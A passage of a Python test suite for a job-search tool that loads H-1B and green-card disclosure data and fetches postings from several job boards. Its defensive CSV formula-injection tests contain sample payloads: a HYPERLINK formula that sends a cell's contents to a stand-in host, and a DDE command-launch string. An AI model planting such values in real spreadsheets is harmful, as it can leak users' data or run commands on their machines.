def test_simple_report_does_not_penalise_withdrawn_filings(monkeypatch, tmp_path, capsys):
    import argparse
    import csv

    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    con = ss.connect()
    con.executemany(
        "INSERT INTO employers (employer_norm, employer_display, certified, denied, "
        "withdrawn, titles, states) VALUES (?,?,?,?,?,?,?)",
        [("steady", "Steady Inc", 100, 0, 0, "[]", "[]"),
         ("churn", "Churn Inc", 100, 0, 60, "[]", "[]")])
    con.executemany(
        "INSERT INTO jobs (job_key, source, company, company_norm, title, location, url, "
        "posted, description) VALUES (?,?,?,?,?,?,?,?,?)",
        [(f"t:{n}", "test", n.title(), n, "Software Engineer", "Austin, TX",
          f"https://example.com/{n}", "2026-11-04", "Python.") for n in ("steady", "churn")])
    con.commit()
    con.close()

    out = tmp_path / "r.csv"
    ss.cmd_report(argparse.Namespace(locations="", any_location=True, include_senior=False,
                                     sponsors_only=False, fuzzy_cutoff=90, top=0,
                                     out=str(out)))
    with open(out, encoding="utf-8-sig", newline="") as fh:
        scores = {r["company"]: r["score"] for r in csv.DictReader(fh)}
    assert scores["Churn"] == scores["Steady"]


# Titles and company names come from other companies' boards. In a CSV, a value
# that starts with =, +, -, @, a tab or a return runs as a formula once the file
# is opened in Excel, Numbers or Google Sheets, so it is written behind an
# apostrophe, which spreadsheets show as text.

FORMULA_TITLE = '=HYPERLINK("https://x.example/?"&A2,"Software Engineer")'


@pytest.mark.parametrize("value, written", [
    (FORMULA_TITLE, "'" + FORMULA_TITLE),
    ("+1 555 0100", "'+1 555 0100"),
    ("-Remote", "'-Remote"),
    ("@Acme", "'@Acme"),
    ("\tTabbed", "'\tTabbed"),
    ("\rReturned", "'\rReturned"),
    ("\nNewline", "'\nNewline"),
    (" =CMD|' /C calc'!A0", "' =CMD|' /C calc'!A0"),
    ("  +1", "'  +1"),
    ("Software Engineer", "Software Engineer"),
    ("Engineer - Platform", "Engineer - Platform"),
    (97, 97),
    (-0.5, -0.5),
    (None, None),
])
def test_a_spreadsheet_cell_cannot_start_a_formula(value, written):
    assert ss.spreadsheet_cell(value) == written


def test_simple_report_writes_a_formula_title_as_text(monkeypatch, tmp_path):
    import argparse
    import csv

    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    con = ss.connect()
    con.execute("INSERT INTO employers (employer_norm, employer_display, certified, denied, "
                "withdrawn, titles, states) VALUES ('acme', 'Acme Inc', 10, 0, 0, '[]', '[]')")
    con.execute("INSERT INTO jobs (job_key, source, company, company_norm, title, location, "
                "url, posted, description) VALUES (?,?,?,?,?,?,?,?,?)",
                ("t:1", "test", "Acme", "acme", FORMULA_TITLE, "Austin, TX",
                 "https://example.com/1", "2026-11-04", "Python."))
    con.commit()
    con.close()

    out = tmp_path / "r.csv"
    ss.cmd_report(argparse.Namespace(locations="", any_location=True, include_senior=False,
                                     sponsors_only=False, fuzzy_cutoff=90, top=0,
                                     out=str(out)))
    with open(out, encoding="utf-8-sig", newline="") as fh:
        (row,) = list(csv.DictReader(fh))
    assert row["title"] == "'" + FORMULA_TITLE
    assert not row["score"].startswith("'")


# ------------------------------------------------- load-lca, several files
#
# DOL has published both ways: FY2025's quarterly files hold one quarter each,
# while the FY2026 Q3 file holds every decision from October through June. So
# each row is filed under the quarter its decision date falls in, and a file
# replaces exactly the quarters it contains. Nothing is counted twice, and
# nothing is lost, whichever kind of file comes in.

Q1, Q2, Q3, Q4 = "2025-12-15", "2026-03-15", "2026-06-15", "2026-09-15"


def _lca_file(path, rows):
    """A minimal disclosure CSV: one certified filing per (employer, decided)."""
    import csv
    with open(path, "w", newline="", encoding="utf-8") as fh:
        w = csv.writer(fh)
        w.writerow(["CASE_STATUS", "EMPLOYER_NAME", "JOB_TITLE", "WORKSITE_STATE",
                    "PW_WAGE_LEVEL", "DECISION_DATE"])
        for name, decided in rows:
            w.writerow(["Certified", name, "Software Engineer", "CA", "II", decided])
    return str(path)


def _load(path, replace=False):
    """load-lca with one file, or with a list of them in one command."""
    import argparse
    paths = [path] if isinstance(path, str) else path
    ss.cmd_load_lca(argparse.Namespace(path=paths, latest=False, replace=replace))


def _employer(tmp_path, norm="acme"):
    import sqlite3
    con = sqlite3.connect(tmp_path / "t.db")
    row = con.execute("SELECT certified, first_fy, last_fy FROM employers "
                      "WHERE employer_norm = ?", (norm,)).fetchone()
    con.close()
    return row


ACME = "Acme Inc"


def test_two_fiscal_years_add_up(monkeypatch, tmp_path):
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    _load(_lca_file(tmp_path / "a.csv", [(ACME, "2025-09-30")] * 3), replace=True)
    _load(_lca_file(tmp_path / "b.csv", [(ACME, Q3)] * 2))
    assert _employer(tmp_path) == (5, 2025, 2026)


def test_single_quarter_files_add_up(monkeypatch, tmp_path):
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    _load(_lca_file(tmp_path / "q3.csv", [(ACME, Q3)] * 2), replace=True)
    _load(_lca_file(tmp_path / "q4.csv", [(ACME, Q4)]))
    assert _employer(tmp_path) == (3, 2026, 2026)


def test_a_year_to_date_file_replaces_the_quarters_it_covers(monkeypatch, tmp_path):
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    _load(_lca_file(tmp_path / "q2.csv", [(ACME, Q1), (ACME, Q2)]), replace=True)
    _load(_lca_file(tmp_path / "q3.csv", [(ACME, Q1), (ACME, Q2), (ACME, Q3)]))
    assert _employer(tmp_path) == (3, 2026, 2026)


def test_an_older_file_keeps_the_newer_quarters(monkeypatch, tmp_path):
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    _load(_lca_file(tmp_path / "q3.csv", [(ACME, Q1), (ACME, Q2), (ACME, Q3)]),
          replace=True)
    _load(_lca_file(tmp_path / "q2.csv", [(ACME, Q1), (ACME, Q2)]))
    assert _employer(tmp_path) == (3, 2026, 2026)


def test_reloading_the_same_file_changes_nothing(monkeypatch, tmp_path):
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    path = _lca_file(tmp_path / "q3.csv", [(ACME, Q1), (ACME, Q3)])
    _load(path, replace=True)
    _load(path)
    assert _employer(tmp_path) == (2, 2026, 2026)


def test_replace_starts_over(monkeypatch, tmp_path):
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    _load(_lca_file(tmp_path / "a.csv", [(ACME, "2025-09-30")] * 3 +
                    [("Old Co", "2025-09-30")] * 4), replace=True)
    _load(_lca_file(tmp_path / "b.csv", [(ACME, Q3)] * 2), replace=True)
    assert _employer(tmp_path) == (2, 2026, 2026)
    assert _employer(tmp_path, "old") is None


# DOL publishes one quarter per file, so load-lca takes several at once. With
# --replace, each kind of filing is cleared before its first file only, and
# nothing changes until every file has been downloaded and read.

def test_several_files_load_in_one_command(monkeypatch, tmp_path):
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    _load(_lca_file(tmp_path / "old.csv", [("Old Co", "2025-09-30")]), replace=True)
    _load([_lca_file(tmp_path / "q3.csv", [(ACME, Q3)] * 2),
           _lca_file(tmp_path / "q4.csv", [(ACME, Q4)])], replace=True)
    assert _employer(tmp_path) == (3, 2026, 2026)
    assert _employer(tmp_path, "old") is None


def test_replace_clears_each_kind_before_its_first_file(monkeypatch, tmp_path):
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    _load(_lca_file(tmp_path / "old.csv", [("Old Co", "2025-09-30")]), replace=True)
    _load(_perm_file(tmp_path / "oldperm.csv", [("Old Co", "Certified", "2025-09-30")]))
    _load([_lca_file(tmp_path / "q3.csv", [(ACME, Q3)]),
           _perm_file(tmp_path / "p1.csv", [(ACME, "Certified", Q1)]),
           _lca_file(tmp_path / "q4.csv", [(ACME, Q4)]),
           _perm_file(tmp_path / "p3.csv", [(ACME, "Certified", Q3)])], replace=True)
    assert _perm(tmp_path) == (2, 2, 2)
    assert _employer(tmp_path, "old") is None


def _serve(files):
    """A requests.get that serves `files` (URL -> bytes) and answers 403 to the
    rest, as DOL does to downloads that do not come from a browser."""
    import io

    def get(url, **kwargs):
        r = requests.Response()
        r.url = url
        r.status_code = 200 if url in files else 403
        r.raw = io.BytesIO(files.get(url, b""))
        return r
    return get


def test_a_refused_download_changes_nothing(monkeypatch, tmp_path):
    # With --replace, storing the first file would clear what was there, so the
    # second must be known to arrive first.
    from pathlib import Path
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    _load(_lca_file(tmp_path / "old.csv", [(ACME, "2025-09-30")] * 3), replace=True)
    q3 = Path(_lca_file(tmp_path / "src.csv", [("New Co", Q3)])).read_bytes()
    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr(requests, "get", _serve({"https://example.com/q3.csv": q3}))
    with pytest.raises(SystemExit, match="Could not download https://example.com/q4.csv"):
        _load(["https://example.com/q3.csv", "https://example.com/q4.csv"], replace=True)
    assert _employer(tmp_path) == (3, 2025, 2025)
    assert _employer(tmp_path, "new") is None


def test_a_missing_local_file_is_reported_before_any_download(monkeypatch, tmp_path):
    # Not after hundreds of MB of DOL files have come down first.
    fetched = []
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr(requests, "get", lambda url, **k: fetched.append(url))
    with pytest.raises(SystemExit, match="No such file: typo.xlsx"):
        _load(["https://example.com/q1.csv", "typo.xlsx"])
    assert fetched == []


def test_an_unreadable_later_file_changes_nothing(monkeypatch, tmp_path):
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    _load(_lca_file(tmp_path / "old.csv", [(ACME, "2025-09-30")] * 3), replace=True)
    broken = tmp_path / "broken.csv"
    broken.write_text("NOT_A_DISCLOSURE_COLUMN\nvalue\n", encoding="utf-8")
    with pytest.raises(SystemExit, match="required column"):
        _load([_lca_file(tmp_path / "q3.csv", [("New Co", Q3)]), str(broken)],
              replace=True)
    assert _employer(tmp_path) == (3, 2025, 2025)
    assert _employer(tmp_path, "new") is None


def test_latest_names_the_four_newest_files_when_dol_refuses(monkeypatch, tmp_path):
    import argparse
    import re
    import onboarding
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    monkeypatch.chdir(tmp_path)
    page = "".join(f'<a href="/media/LCA_Disclosure_Data_FY{y}_Q{q}.xlsx">FY{y} Q{q}</a>'
                   for y, q in [(2025, 4), (2026, 1), (2026, 2), (2026, 3), (2026, 4)])
    monkeypatch.setattr(requests, "get",
                        _serve({onboarding.DOL_PERFORMANCE_PAGE: page.encode()}))
    with pytest.raises(SystemExit) as exc:
        ss.cmd_load_lca(argparse.Namespace(path=[], latest=True, replace=True))
    message = str(exc.value)
    for q in (1, 2, 3, 4):
        assert f"https://www.dol.gov/media/LCA_Disclosure_Data_FY2026_Q{q}.xlsx" in message
    assert "FY2025_Q4" not in message
    # The command that loads them once downloaded, in order, clearing first.
    assert re.search(r"load-lca .*FY2026_Q1\.xlsx.*FY2026_Q2\.xlsx.*FY2026_Q3\.xlsx"
                     r".*FY2026_Q4\.xlsx.* --replace", message)


def test_load_counts_client_site_placements_and_new_hires(monkeypatch, tmp_path):
    import csv
    import sqlite3
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    path = tmp_path / "q3.csv"
    with open(path, "w", newline="", encoding="utf-8") as fh:
        w = csv.writer(fh)
        w.writerow(["CASE_STATUS", "EMPLOYER_NAME", "DECISION_DATE",
                    "SECONDARY_ENTITY", "NEW_EMPLOYMENT"])
        w.writerows([["Certified", "Placer Inc", "2026-06-30", "Yes", "1"],
                     ["Certified", "Placer Inc", "2026-06-30", "Yes", "0"],
                     ["Certified", "Placer Inc", "2026-06-30", "No", "0"],
                     ["Certified", "Placer Inc", "2026-06-30", "No", ""]])
    _load(str(path), replace=True)
    con = sqlite3.connect(tmp_path / "t.db")
    row = con.execute("SELECT secondary, new_hires FROM employers "
                      "WHERE employer_norm = 'placer'").fetchone()
    con.close()
    assert row == (2, 1)


# ------------------------------------------------------- prebuilt table
#
# export-lca writes the per-quarter table and a pointer with its checksum;
# load-lca --prebuilt reads them back. Tests use local paths, never the network.

def _employers(db):
    import sqlite3
    con = sqlite3.connect(db)
    rows = sorted(con.execute("SELECT employer_norm, certified, first_fy, last_fy, "
                              "secondary, new_hires FROM employers"))
    con.close()
    return rows


def _prebuilt(pointer, replace=False):
    import argparse
    ss.cmd_load_lca(argparse.Namespace(path=None, latest=False, prebuilt=str(pointer),
                                       replace=replace))


def _export(monkeypatch, tmp_path):
    import argparse
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "source.db"))
    _load(_lca_file(tmp_path / "a.csv", [(ACME, "2025-09-30")] * 3 +
                    [(ACME, Q1), ("Globex", Q1)]), replace=True)
    out = tmp_path / "release" / "lca.ndjson.gz"
    out.parent.mkdir()
    ss.cmd_export_lca(argparse.Namespace(out=str(out)))
    return out, out.with_name("lca.json")


def test_export_and_prebuilt_load_round_trip(monkeypatch, tmp_path):
    _, pointer = _export(monkeypatch, tmp_path)
    meta = json.loads(pointer.read_text(encoding="utf-8"))
    assert meta["file"] == "lca.ndjson.gz" and len(meta["sha256"]) == 64
    assert meta["quarters"] == "FY2025 Q4, FY2026 Q1"

    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "fresh.db"))
    _prebuilt(pointer, replace=True)
    assert _employers(tmp_path / "fresh.db") == _employers(tmp_path / "source.db")


def test_a_tampered_prebuilt_file_changes_nothing(monkeypatch, tmp_path):
    data, pointer = _export(monkeypatch, tmp_path)
    data.write_bytes(data.read_bytes() + b"x")
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "fresh.db"))
    _load(_lca_file(tmp_path / "b.csv", [("Initech", Q3)]), replace=True)
    before = _employers(tmp_path / "fresh.db")
    with pytest.raises(SystemExit, match="checksum"):
        _prebuilt(pointer, replace=True)
    assert _employers(tmp_path / "fresh.db") == before


def test_prebuilt_table_combines_with_a_dol_file(monkeypatch, tmp_path):
    _, pointer = _export(monkeypatch, tmp_path)
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "fresh.db"))
    _prebuilt(pointer, replace=True)
    _load(_lca_file(tmp_path / "b.csv", [(ACME, Q3)] * 2))
    import sqlite3
    con = sqlite3.connect(tmp_path / "fresh.db")
    assert con.execute("SELECT certified, first_fy, last_fy FROM employers "
                       "WHERE employer_norm = 'acme'").fetchone() == (6, 2025, 2026)
    con.close()


def test_ties_in_top_lists_break_alphabetically():
    # So a table rebuilt from the prebuilt file lists titles in the same order
    # as the database it was exported from, whatever order the rows came in.
    assert list(ss._top({"b": 1, "a": 1, "c": 2}, 3)) == ["c", "a", "b"]
    assert list(ss._top({"a": 1, "b": 1, "c": 2}, 3)) == ["c", "a", "b"]


# ------------------------------------------------- green card (PERM) filings
#
# load-lca recognises a PERM disclosure file by its columns and stores it per
# quarter beside the LCA filings, with the same combining rules.

def _perm_file(path, rows):
    """A minimal PERM CSV in the FY2024+ layout: (employer, status, decided)."""
    import csv
    with open(path, "w", newline="", encoding="utf-8") as fh:
        w = csv.writer(fh)
        w.writerow(["CASE_NUMBER", "CASE_STATUS", "DECISION_DATE", "EMP_BUSINESS_NAME",
                    "JOB_TITLE"])
        for i, (name, status, decided) in enumerate(rows):
            w.writerow([f"G-{i}", status, decided, name, "Software Engineer"])
    return str(path)


def _perm(tmp_path, norm="acme"):
    import sqlite3
    con = sqlite3.connect(tmp_path / "t.db")
    row = con.execute("SELECT certified, perm_certified, perm_filed FROM employers "
                      "WHERE employer_norm = ?", (norm,)).fetchone()
    con.close()
    return row


def test_perm_file_adds_green_card_counts(monkeypatch, tmp_path):
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    _load(_lca_file(tmp_path / "lca.csv", [(ACME, Q3)] * 2), replace=True)
    _load(_perm_file(tmp_path / "perm.csv", [
        (ACME, "Certified", Q3), (ACME, "Certified - Expired", Q2),
        (ACME, "Denied", Q3), (ACME, "Withdrawn", Q1)]))
    assert _perm(tmp_path) == (2, 2, 4)


def test_perm_only_employer_is_kept(monkeypatch, tmp_path):
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    _load(_lca_file(tmp_path / "lca.csv", [(ACME, Q3)]), replace=True)
    _load(_perm_file(tmp_path / "perm.csv", [("Globex Inc", "Certified", Q3)]))
    assert _perm(tmp_path, "globex") == (0, 1, 1)


def test_reloading_a_perm_file_changes_nothing_and_keeps_lca(monkeypatch, tmp_path):
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    _load(_lca_file(tmp_path / "lca.csv", [(ACME, Q3)] * 3), replace=True)
    path = _perm_file(tmp_path / "perm.csv", [(ACME, "Certified", Q3)])
    _load(path)
    _load(path)
    assert _perm(tmp_path) == (3, 1, 1)


def test_prebuilt_table_carries_perm_filings(monkeypatch, tmp_path):
    import argparse
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    _load(_lca_file(tmp_path / "lca.csv", [(ACME, Q3)]), replace=True)
    _load(_perm_file(tmp_path / "perm.csv", [(ACME, "Certified", Q3)] * 2))
    out = tmp_path / "release" / "lca.ndjson.gz"
    out.parent.mkdir()
    ss.cmd_export_lca(argparse.Namespace(out=str(out)))
    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "fresh.db"))
    _prebuilt(out.with_name("lca.json"), replace=True)
    import sqlite3
    con = sqlite3.connect(tmp_path / "fresh.db")
    assert con.execute("SELECT certified, perm_certified FROM employers "
                       "WHERE employer_norm = 'acme'").fetchone() == (1, 2)
    con.close()


# ------------------------------------------------------------------ amazon

def _amazon_job(n, **extra):
    job = {"id_icims": str(n), "title": f"Software Development Engineer {n}",
           "normalized_location": "Seattle, Washington, USA", "location": "US, WA, Seattle",
           "job_path": f"/en/jobs/{n}/sde", "posted_date": "November  6, 2026",
           "description": "<p>Build services.</p>",
           "basic_qualifications": "- 3+ years of professional software development experience",
           "preferred_qualifications": "- Master's degree in computer science"}
    job.update(extra)
    return job


class _AmazonAPI:
    """Serves pages of `jobs`, recording each request's parameters."""

    def __init__(self, jobs, page=None):
        self.jobs, self.page, self.calls = jobs, page, []

    def __call__(self, url, params=None, headers=None, timeout=None):
        assert url == "https://www.amazon.jobs/en/search.json"
        params = list(params)
        self.calls.append(params)
        offset, limit = int(dict(params)["offset"]), int(dict(params)["result_limit"])
        r = requests.Response()
        r.status_code = 200
        rows = self.page if self.page is not None else self.jobs[offset:offset + limit]
        r._content = json.dumps({"hits": len(self.jobs), "jobs": rows}).encode()
        return r


def test_amazon_job_becomes_a_posting_with_its_qualifications(monkeypatch):
    monkeypatch.setattr(requests, "get", _AmazonAPI([_amazon_job(7)]))
    job, = ss.fetch_amazon("software-development")
    assert job["job_key"] == "amazon:7" and job["source"] == "amazon"
    assert job["location"] == "Seattle, Washington, USA"
    assert job["url"] == "https://www.amazon.jobs/en/jobs/7/sde"
    assert job["posted"] == "2026-11-06"
    # The experience requirement lives in the qualifications, which the
    # report's filters must see.
    assert "Build services." in job["description"]
    assert "3+ years of professional software development" in job["description"]


def test_amazon_pages_us_jobs_in_the_chosen_categories(monkeypatch):
    api = _AmazonAPI([_amazon_job(n) for n in range(ss.AMAZON_PAGE + 5)])
    monkeypatch.setattr(requests, "get", api)
    jobs = ss.fetch_amazon("software-development, data-science")
    assert len(jobs) == ss.AMAZON_PAGE + 5 and len(api.calls) == 2
    first = api.calls[0]
    assert ("normalized_country_code[]", "USA") in first and ("sort", "recent") in first
    assert [v for k, v in first if k == "category[]"] == ["software-development", "data-science"]


def test_amazon_all_searches_every_category(monkeypatch):
    api = _AmazonAPI([_amazon_job(1)])
    monkeypatch.setattr(requests, "get", api)
    ss.fetch_amazon("all")
    assert not [v for k, v in api.calls[0] if k == "category[]"]


def test_amazon_stops_when_the_api_repeats_a_page(monkeypatch):
    # An API that ignores `offset` must not loop to the page cap.
    api = _AmazonAPI([], page=[_amazon_job(n) for n in range(ss.AMAZON_PAGE)])
    monkeypatch.setattr(requests, "get", api)
    assert len(ss.fetch_amazon("all")) == ss.AMAZON_PAGE
    assert len(api.calls) == 2


def test_amazon_links_only_to_its_own_site(monkeypatch):
    jobs = [_amazon_job(1, job_path="https://evil.example/steal"), _amazon_job(2, posted_date="soon")]
    monkeypatch.setattr(requests, "get", _AmazonAPI(jobs))
    first, second = ss.fetch_amazon("all")
    assert first["url"] == ""
    assert second["posted"] == ""  # an unreadable date is left blank, not guessed


# --------------------------------------------------------------- eightfold

class _EightfoldAPI:
    """A fake Eightfold PCSX tenant. `refuse` maps a path to how many 429s to
    send before answering."""

    def __init__(self, positions, refuse=None):
        self.positions, self.refuse, self.calls = positions, dict(refuse or {}), []

    def __call__(self, url, params=None, headers=None, timeout=None):
        path = url.split("/api/pcsx/")[1]
        self.calls.append((path, dict(params)))
        r = requests.Response()
        if self.refuse.get(path, 0) > 0:
            self.refuse[path] -= 1
            r.status_code, r._content = 429, b"Please try again later"
            return r
        r.status_code = 200
        if path == "search":
            start, query = int(params["start"]), params["query"]
            rows = [p for p in self.positions if query in p.get("queries", [query])][start:start + ss.EIGHTFOLD_PAGE]
            body = {"data": {"count": len(self.positions), "positions": rows}}
        else:
            position = next(p for p in self.positions if p["id"] == params["position_id"])
            body = {"data": {"jobDescription": f"<p>About {position['name']}</p>",
                             "publicUrl": position.get("publicUrl", f"https://careers.example.com/job/{position['id']}")}}
        r._content = json.dumps(body).encode()
        return r


def _position(n, name="Software Engineer", **extra):
    return {"id": n, "name": name, "locations": ["United States, Washington, Redmond"],
            "postedTs": 1793930550, "positionUrl": f"/careers/job/{n}", **extra}


@pytest.fixture
def no_sleep(monkeypatch):
    monkeypatch.setattr(ss.time, "sleep", lambda seconds: None)


def test_eightfold_reads_us_postings_with_descriptions(monkeypatch, no_sleep):
    api = _EightfoldAPI([_position(1)])
    monkeypatch.setattr(requests, "get", api)
    job, = ss.fetch_eightfold("careers.example.com/careers?domain=example.com&query=software engineer")
    assert job["job_key"] == "eightfold:careers.example.com:1" and job["source"] == "eightfold"
    assert job["location"] == "United States, Washington, Redmond"
    assert job["url"] == "https://careers.example.com/job/1"
    assert job["posted"] == "2026-11-06"
    assert "About Software Engineer" in job["description"]
    search = api.calls[0][1]
    assert search["domain"] == "example.com" and search["location"] == "United States"
    assert search["query"] == "software engineer" and search["sort_by"] == "timestamp"


def test_eightfold_skips_senior_titles_without_asking_for_them(monkeypatch, no_sleep):
    api = _EightfoldAPI([_position(1, "Senior Software Engineer"), _position(2, "Software Engineer II"),
                         _position(3, "Principal Applied Scientist"), _position(4, "Software Engineer")])
    monkeypatch.setattr(requests, "get", api)
    jobs = ss.fetch_eightfold("careers.example.com/careers?domain=example.com")
    assert [job["job_key"] for job in jobs] == ["eightfold:careers.example.com:4"]
    assert [params["position_id"] for path, params in api.calls if path == "position_details"] == [4]


def test_eightfold_waits_out_a_rate_limit(monkeypatch, no_sleep):
    api = _EightfoldAPI([_position(1)], refuse={"search": 2})
    monkeypatch.setattr(requests, "get", api)
    assert len(ss.fetch_eightfold("careers.example.com/careers?domain=example.com")) == 1


def test_eightfold_keeps_what_it_read_when_the_site_keeps_refusing(monkeypatch, no_sleep):
    api = _EightfoldAPI([_position(1), _position(2)])
    monkeypatch.setattr(requests, "get", api)
    original = api.__call__

    def refuse_second_detail(url, params=None, **kwargs):
        if url.endswith("position_details") and params["position_id"] == 2:
            api.refuse["position_details"] = 99
        return original(url, params=params, **kwargs)

    monkeypatch.setattr(requests, "get", refuse_second_detail)
    jobs = ss.fetch_eightfold("careers.example.com/careers?domain=example.com")
    assert [job["job_key"] for job in jobs] == ["eightfold:careers.example.com:1"]


def test_eightfold_fails_when_nothing_could_be_read(monkeypatch, no_sleep):
    monkeypatch.setattr(requests, "get", _EightfoldAPI([_position(1)], refuse={"search": 99}))
    with pytest.raises(RuntimeError, match="slow down"):
        ss.fetch_eightfold("careers.example.com/careers?domain=example.com")


def test_eightfold_dedupes_across_queries_and_rejects_foreign_links(monkeypatch, no_sleep):
    api = _EightfoldAPI([_position(1, publicUrl="https://evil.example/job")])
    monkeypatch.setattr(requests, "get", api)
    jobs = ss.fetch_eightfold("careers.example.com/careers?domain=example.com&query=a&query=b")
    assert len(jobs) == 1
    assert jobs[0]["url"] == "https://careers.example.com/careers/job/1"  # its own site, not the foreign link


def test_workday_slug_can_narrow_a_big_board_by_category(monkeypatch):
    # Walmart's board is mostly store roles; its Technology category is 767.
    sent = []

    def fake_post(url, headers=None, timeout=None, json=None):
        sent.append((url, json["appliedFacets"]))
        r = requests.Response()
        r.status_code, r._content = 200, b'{"total": 0, "jobPostings": []}'
        return r

    monkeypatch.setattr(requests, "post", fake_post)
    ss.fetch_workday("walmart/wd504/WalmartExternal?jobFamilyGroup=tech&jobFamilyGroup=data")
    ss.fetch_workday("adobe/wd5/external_experienced")
    assert sent[0] == ("https://walmart.wd504.myworkdayjobs.com/wday/cxs/walmart/WalmartExternal/jobs",
                       {"jobFamilyGroup": ["tech", "data"]})
    assert sent[1][1] == {}


def test_every_shipped_board_names_its_slug_and_employer_as_text():
    """YAML reads an unquoted 8451 as a number, which broke the 84.51 entry."""
    from pathlib import Path

    import yaml
    shipped = Path(ss.__file__).resolve().parent / "companies.yaml"
    companies = yaml.safe_load(shipped.read_text(encoding="utf-8"))["companies"]
    not_text = [(provider, entry) for provider, entries in companies.items() for entry in entries
                if not all(isinstance(entry.get(key, ""), str) for key in ("slug", "name", "lca_name", "domain"))]
    assert not_text == []


# ---------------------------------------------- Greenhouse / Lever / Ashby

def _json_response(payload, status=200):
    r = requests.Response()
    r.status_code = status
    r._content = json.dumps(payload).encode("utf-8")
    return r


def test_fetch_greenhouse_parses_dates_location_and_escaped_html(monkeypatch):
    seen_urls = []
    payload = {"jobs": [
        {
            "id": 101,
            "title": "Software Engineer",
            "location": {"name": "San Francisco, CA"},
            "absolute_url": "https://boards.greenhouse.io/acme/jobs/101",
            "first_published": "2026-03-10T14:22:00-04:00",
            "updated_at": "2026-04-01T09:00:00-04:00",
            "content": "&lt;p&gt;Build &lt;b&gt;APIs&lt;/b&gt;&lt;/p&gt;&lt;li&gt;Python&lt;/li&gt;",
        },
        {
            "id": 102,
            "title": "Data Analyst",
            "location": None,
            "absolute_url": "https://boards.greenhouse.io/acme/jobs/102",
            "updated_at": "2026-04-02T12:00:00Z",
            "content": "",
        },
    ]}

    def fake_get(url, **kwargs):
        seen_urls.append(url)
        return _json_response(payload)

    monkeypatch.setattr(requests, "get", fake_get)
    jobs = ss.fetch_greenhouse("acme")
    assert seen_urls == ["https://boards-api.greenhouse.io/v1/boards/acme/jobs?content=true"]
    assert len(jobs) == 2
    assert jobs[0]["job_key"] == "greenhouse:acme:101"
    assert jobs[0]["source"] == "greenhouse"
    assert jobs[0]["location"] == "San Francisco, CA"
    # first_published wins over a later updated_at bulk edit.
    assert jobs[0]["posted"] == "2026-03-10"
    assert "Build APIs" in jobs[0]["description"]
    assert "Python" in jobs[0]["description"]
    assert jobs[1]["location"] == ""
    assert jobs[1]["posted"] == "2026-04-02"


def test_fetch_lever_parses_timestamp_categories_and_lists(monkeypatch):
    seen_urls = []
    # 2026-03-15T00:00:00Z in milliseconds
    created_ms = 1773532800 * 1000
    payload = [
        {
            "id": "abc-1",
            "text": "Backend Engineer",
            "categories": {"location": "New York, NY"},
            "hostedUrl": "https://jobs.lever.co/acme/abc-1",
            "createdAt": created_ms,
            "descriptionPlain": "Join our platform team.",
            "lists": [
                {"text": "Requirements", "content": "<li>Python and SQL</li><li>0-1 years</li>"},
            ],
        },
        {
            "id": "abc-2",
            "text": "ML Intern",
            "categories": None,
            "hostedUrl": "https://jobs.lever.co/acme/abc-2",
            "createdAt": None,
            "descriptionPlain": None,
            "lists": None,
        },
    ]

    def fake_get(url, **kwargs):
        seen_urls.append(url)
        return _json_response(payload)

    monkeypatch.setattr(requests, "get", fake_get)
    jobs = ss.fetch_lever("acme")
    assert seen_urls == ["https://api.lever.co/v0/postings/acme?mode=json"]
    assert len(jobs) == 2
    assert jobs[0]["job_key"] == "lever:acme:abc-1"
    assert jobs[0]["source"] == "lever"
    assert jobs[0]["title"] == "Backend Engineer"
    assert jobs[0]["location"] == "New York, NY"
    assert jobs[0]["posted"] == "2026-03-15"
    assert "Join our platform team." in jobs[0]["description"]
    assert "Python and SQL" in jobs[0]["description"]
    assert "<li>" not in jobs[0]["description"]
    assert jobs[1]["location"] == ""
    assert jobs[1]["posted"] == ""
    assert jobs[1]["description"] == ""


def test_fetch_ashby_parses_jobs_and_url_fallback(monkeypatch):
    seen_urls = []
    payload = {"jobs": [
        {
            "id": "ash-1",
            "title": "ML Engineer",
            "location": "Remote - US",
            "jobUrl": "https://jobs.ashbyhq.com/acme/ash-1",
            "applyUrl": "https://jobs.ashbyhq.com/acme/ash-1/apply",
            "publishedAt": "2026-04-05T18:30:00.000Z",
            "descriptionPlain": "Train models with PyTorch.",
        },
        {
            "id": "ash-2",
            "title": "Data Engineer",
            "location": None,
            "jobUrl": "",
            "applyUrl": "https://jobs.ashbyhq.com/acme/ash-2/apply",
            "publishedAt": None,
            "descriptionPlain": "<p>SQL pipelines</p>",
        },
    ]}

    def fake_get(url, **kwargs):
        seen_urls.append(url)
        return _json_response(payload)

    monkeypatch.setattr(requests, "get", fake_get)
    jobs = ss.fetch_ashby("acme")
    assert seen_urls == ["https://api.ashbyhq.com/posting-api/job-board/acme?includeCompensation=true"]
    assert len(jobs) == 2
    assert jobs[0]["job_key"] == "ashby:acme:ash-1"
    assert jobs[0]["source"] == "ashby"
